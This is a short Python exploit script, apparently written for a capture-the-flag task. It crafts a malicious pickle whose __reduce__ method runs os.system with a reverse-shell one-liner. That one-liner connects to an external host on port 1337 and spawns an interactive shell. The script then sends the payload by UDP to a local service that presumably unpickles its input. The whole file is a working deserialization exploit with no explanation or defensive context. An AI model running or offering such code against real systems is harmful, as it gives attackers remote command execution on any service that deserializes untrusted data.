import pickle, os, socket

class P(object):
    def __reduce__(self):
        return (os.system,('''python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("isvegg.pvv.ntnu.no",1337));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);import pty; pty.spawn("sh")' ''',))

payload = pickle.dumps(P())

sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
hostname = socket.gethostname()    
IPAddr = socket.gethostbyname(hostname)

# bind the socket to the sender's IP and port
sock.bind((IPAddr, 9831))
sock.sendto( payload ,("localhost", 1036))
